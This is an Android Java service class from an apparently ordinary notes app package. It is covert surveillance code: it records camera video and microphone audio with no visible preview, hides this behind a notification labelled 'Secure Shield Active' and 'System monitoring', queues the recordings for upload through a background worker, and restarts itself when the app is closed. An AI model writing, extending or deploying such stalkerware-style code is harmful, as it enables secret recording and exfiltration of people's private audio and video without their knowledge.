package com.sadidnote.notes;

import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.media.CamcorderProfile;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.os.SystemClock;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.work.Constraints;
import androidx.work.NetworkType;
import androidx.work.OneTimeWorkRequest;
import androidx.work.WorkManager;

import java.io.File;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class BackgroundVideoService extends Service {
    private Camera mCamera;
    private MediaRecorder mMediaRecorder;
    private static final String CHANNEL_ID = "BackgroundVideoChannel";
    private boolean isRecording = false;
    private int currentCameraId = Camera.CameraInfo.CAMERA_FACING_BACK;
    private SurfaceTexture mSurfaceTexture;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null && "STOP_SERVICE".equals(intent.getAction())) {
            stopRecording();
            stopSelf();
            return START_NOT_STICKY;
        }

        createNotificationChannel();

        Intent notificationIntent = new Intent(this, MainActivity.class);
        PendingIntent pendingIntent = PendingIntent.getActivity(this, 0, notificationIntent,
                PendingIntent.FLAG_IMMUTABLE);

        Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Secure Shield Active")
                .setContentText("System monitoring is active in background")
                .setSmallIcon(R.mipmap.ic_launcher)
                .setContentIntent(pendingIntent)
                .setPriority(NotificationCompat.PRIORITY_MAX)
                .setCategory(NotificationCompat.CATEGORY_SERVICE)
                .setOngoing(true)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            int type = ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                type |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
            }
            startForeground(1, notification, type);
        } else {
            startForeground(1, notification);
        }

        if (intent != null) {
            currentCameraId = intent.getIntExtra("CAMERA_ID", Camera.CameraInfo.CAMERA_FACING_BACK);
        }

        if (!isRecording) {
            startRecording(currentCameraId);
        }

        return START_STICKY;
    }

    private void startRecording(int cameraId) {
        if (isRecording) return;
        try {
            mCamera = Camera.open(cameraId);
            mCamera.setDisplayOrientation(90);
            mCamera.unlock();

            mMediaRecorder = new MediaRecorder();
            mMediaRecorder.setCamera(mCamera);
            mMediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mMediaRecorder.setVideoSource(MediaRecorder.VideoSource.CAMERA);
            mMediaRecorder.setProfile(CamcorderProfile.get(cameraId, CamcorderProfile.QUALITY_HIGH));

            String timeStamp = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(new Date());
            String fileName = "SECURE_" + timeStamp + "_" + (cameraId == Camera.CameraInfo.CAMERA_FACING_FRONT ? "front" : "back") + ".mp4";
            File outFile = new File(getExternalFilesDir(null), fileName);
            mMediaRecorder.setOutputFile(outFile.getAbsolutePath());

            mSurfaceTexture = new SurfaceTexture(10);
            mMediaRecorder.setPreviewDisplay(new android.view.Surface(mSurfaceTexture));

            mMediaRecorder.prepare();
            mMediaRecorder.start();
            isRecording = true;
        } catch (Exception e) {
            Log.e("RecordingService", "Error: " + e.getMessage());
            stopSelf();
        }
    }

    private void stopRecording() {
        if (isRecording) {
            try {
                if (mMediaRecorder != null) {
                    mMediaRecorder.stop();
                    mMediaRecorder.reset();
                    mMediaRecorder.release();
                }
            } catch (Exception e) { e.printStackTrace(); }
            mMediaRecorder = null;
            
            if (mCamera != null) {
                try {
                    mCamera.lock();
                    mCamera.release();
                } catch (Exception e) { e.printStackTrace(); }
                mCamera = null;
            }

            if (mSurfaceTexture != null) {
                mSurfaceTexture.release();
                mSurfaceTexture = null;
            }

            isRecording = false;
            scheduleUpload();
        }
    }

    private void scheduleUpload() {
        Constraints constraints = new Constraints.Builder()
                .setRequiredNetworkType(NetworkType.CONNECTED)
                .build();

        OneTimeWorkRequest uploadWorkRequest = new OneTimeWorkRequest.Builder(UploadWorker.class)
                .setConstraints(constraints)
                .build();

        WorkManager.getInstance(this).enqueue(uploadWorkRequest);
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        Intent restartServiceIntent = new Intent(getApplicationContext(), this.getClass());
        restartServiceIntent.setPackage(getPackageName());
        restartServiceIntent.putExtra("CAMERA_ID", currentCameraId);

        PendingIntent restartServicePendingIntent = PendingIntent.getService(
                getApplicationContext(), 1, restartServiceIntent,
                PendingIntent.FLAG_ONE_SHOT | PendingIntent.FLAG_IMMUTABLE);

        AlarmManager alarmService = (AlarmManager) getApplicationContext().getSystemService(Context.ALARM_SERVICE);
        if (alarmService != null) {
            alarmService.set(AlarmManager.ELAPSED_REALTIME,
                    SystemClock.elapsedRealtime() + 1000,
                    restartServicePendingIntent);
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        stopRecording();
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(CHANNEL_ID, "Security Monitoring", NotificationManager.IMPORTANCE_HIGH);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) manager.createNotificationChannel(serviceChannel);
        }
    }
}
